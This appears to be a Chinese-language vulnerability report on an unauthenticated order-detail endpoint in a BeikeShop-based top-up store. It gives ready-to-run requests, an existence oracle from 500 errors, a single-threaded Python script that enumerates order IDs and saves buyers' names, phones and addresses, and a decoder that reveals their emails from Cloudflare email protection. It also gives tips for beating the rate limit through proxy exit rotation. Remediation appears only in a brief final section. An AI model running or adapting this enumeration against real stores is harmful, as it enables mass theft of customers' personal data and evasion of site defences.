# HCTopup store /api/orders/{id} 零鉴权订单详情 + 全站买家 PII 枚举

## 0. 一句话

`GET /api/orders/{id}` 没有鉴权、没有归属校验，按订单数字主键直接吐整单；不存在的 id 走一条**业务层 500 错误**（`No query results for model [Beike\Models\Order] N`），与 200 一起构成干净的存在性 oracle。id 为稀疏自增，实测密度约 20%，1..4900 预估 800–1000 单可读。配合 `/dg/checked_success/{order_number}` 页面内嵌的 Cloudflare email-protection，可离线解出每单收件邮箱。

## 1. 前置条件

- 目标为 BeikeShop / Laravel 系商城：错误体直接出现 `Beike\Models\Order`。
- 零账号 / 零 Cookie / 零 Token / 零 Authorization。
- 通道：`requests` 必须走平台代理（`HTTP(S)_PROXY 127.0.0.1:21139`），**单线程、每发间隔 ≥0.5s**。
- 直连连扫会被 nginx 层统一 `403 / 548B` 拦成同质响应：那是频率墙，不是"入口不存在"。`proxy_pool_control rotate` 换出口后立刻恢复。

## 2. 主判据（三态）

| 观测 | 结论 |
|---|---|
| `200` + `{"status":"success","message":"Get Successfully!","data":{...}}` | 订单存在，整单可读 |
| `500` + `{"code":500,"message":"No query results for model [Beike\\Models\\Order] N"}` | 订单不存在（干净的存在性 oracle） |
| `403` + 恒定 548B | 频率墙，降速 / 换出口，不要判"入口不存在" |

## 3. 正控请求（命中）

```http
GET /api/orders/100 HTTP/1.1
Host: store.<TARGET>
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
(无 Cookie)
```

```json
HTTP/1.1 200
{"status":"success","message":"Get Successfully!","data":{
  "id":100,"number":"<ORDER_NO>","status_format":"Completed","total":"4.2800",
  "shipping_customer_name":"<REDACTED_PII>","shipping_telephone":"<REDACTED_PII>",
  "shipping_address_1":"<REDACTED_PII>","shipping_zipcode":"<REDACTED_PII>",
  "payment_method_code":"wallet_pay",
  "order_products":[{"product_id":40,"sku":"1173991","name":"<SKU_NAME>"}],
  "order_histories":[{"status":"unpaid"},{"status":"paid"},{"status":"shipped"},{"status":"completed"}],
  "order_shipments":[{"express_company":"automatic delivery","express_number":"000"}]}}
```

## 4. 阴性对照（必做）

```http
GET /api/orders/1 HTTP/1.1
Host: store.<TARGET>
Accept: application/json
```

```json
HTTP/1.1 500
{"code":500,"message":"No query results for model [Beike\\Models\\Order] 1"}
```

实测同批：`/250`、`/4900` → 500；`/500`、`/2000`、`/3000`、`/4800` → 200 且 data 完整。二态稳定，可重复。

## 5. 批量枚举（0.5s 间隔、单线程）

```python
import os, time, requests
s = requests.Session(); s.trust_env = False           # 显式走平台代理
P = {"http": "http://127.0.0.1:21139", "https": "http://127.0.0.1:21139"}
B = "https://store.<TARGET>"
for i in range(1, 4901):
    try:
        r = s.get(f"{B}/api/orders/{i}", headers={"Accept": "application/json"},
                  proxies=P, timeout=15)
    except Exception:
        time.sleep(1.0); continue
    if r.status_code == 200 and '"status":"success"' in r.text:
        open(f"order_{i}.json", "w").write(r.text)
    elif r.status_code == 403:
        print("rate-gated at", i, r.content[:80]); time.sleep(3); continue
    time.sleep(0.5)
```

实测 1–120 段：2 分钟命中 24 单、0 次 403，密度 ~20%。

## 6. 订单号 → 收件邮箱明文（cfemail 解码）

```http
GET /dg/checked_success/<ORDER_NO> HTTP/1.1
Host: store.<TARGET>
(无 Cookie)
```

页面内嵌：`<span class="__cf_email__" data-cfemail="572332242366...">`

解码（首位 2 个 hex 为 key，之后每 2 个 hex 与 key 异或）：

```python
def cfdecode(h: str) -> str:
    k = int(h[:2], 16)
    return "".join(chr(int(h[i:i+2], 16) ^ k) for i in range(2, len(h), 2))

# <span class="__cf_email__" data-cfemail="..."> → 邮箱明文
```

某单实测该页 200 / 130287B，cfemail 可稳定解出明文邮箱。

## 7. 失败时的常见原因

1. **直连连扫**：nginx 统一 `403/548B`，看起来像"整站封了"。这是频率墙，改平台代理 + ≥0.5s，必要时 rotate 出口。
2. **把 500 当成服务端故障**：`No query results for model [...]` 是业务层"没有这条"，恰恰是 oracle 的正半区。
3. **忘了 `Accept: application/json`**：部分 BeikeShop 路由会回 HTML 或 302，看不到 JSON 判据。
4. **id 从 1 连续扫到 4900 才算完**：稀疏主键密度约 20%，中间大量 500 属正常。
5. **cfemail 直接拿 data-cfemail 当明文**：必须按 key 异或解码；Cloudflare 也可能换用其它混淆形态，先确认标签是 `__cf_email__`。

## 8. 影响边界

- 已证：零凭据读取他人订单全文 + 全站 PII 可按 id 枚举；收件邮箱可离线解出。
- 未证：邮箱 → 账号接管（未对目标账号做任何口令验证）。
- 处置建议：`/api/orders/{id}` 增加会话归属校验或改为不可枚举的随机单号；订单详情按 owner 投影；`/dg/checked_success/{sn}` 同样加归属校验；收敛 `/api/orders/*` 的 500 错误文案（改为统一 404）。